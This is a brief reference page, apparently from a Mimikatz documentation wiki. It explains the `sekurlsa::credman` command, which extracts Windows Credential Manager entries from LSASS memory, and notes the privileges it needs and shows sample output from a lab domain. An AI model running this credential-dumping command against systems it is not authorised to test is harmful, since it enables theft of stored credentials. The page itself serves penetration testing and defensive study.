---
authors: ShutdownRepo
category: mimikatz
---

# credman

`sekurlsa::credman` lists Credentials Manager by targeting the Microsoft Local Security Authority Server DLL ([lsasrv.dll](https://windows10dll.nirsoft.net/lsasrv\_dll.html)).

> [!WARNING]
> This command requires elevated privileges (by previously running [`privilege::debug`](../privilege/debug.md) or by executing Mimikatz as the `NT-AUTHORITY\SYSTEM` account).

```
mimikatz # sekurlsa::credman

Authentication Id : 0 ; 697146 (00000000:000aa33a)
Session           : Service from 0
User Name         : MediaAdmin$
Domain            : hacklab
Logon Server      : DC
Logon Time        : 10/17/2021 4:22:01 AM
SID               : S-1-5-21-2725560159-1428537199-2260736313-1427
        credman :
```
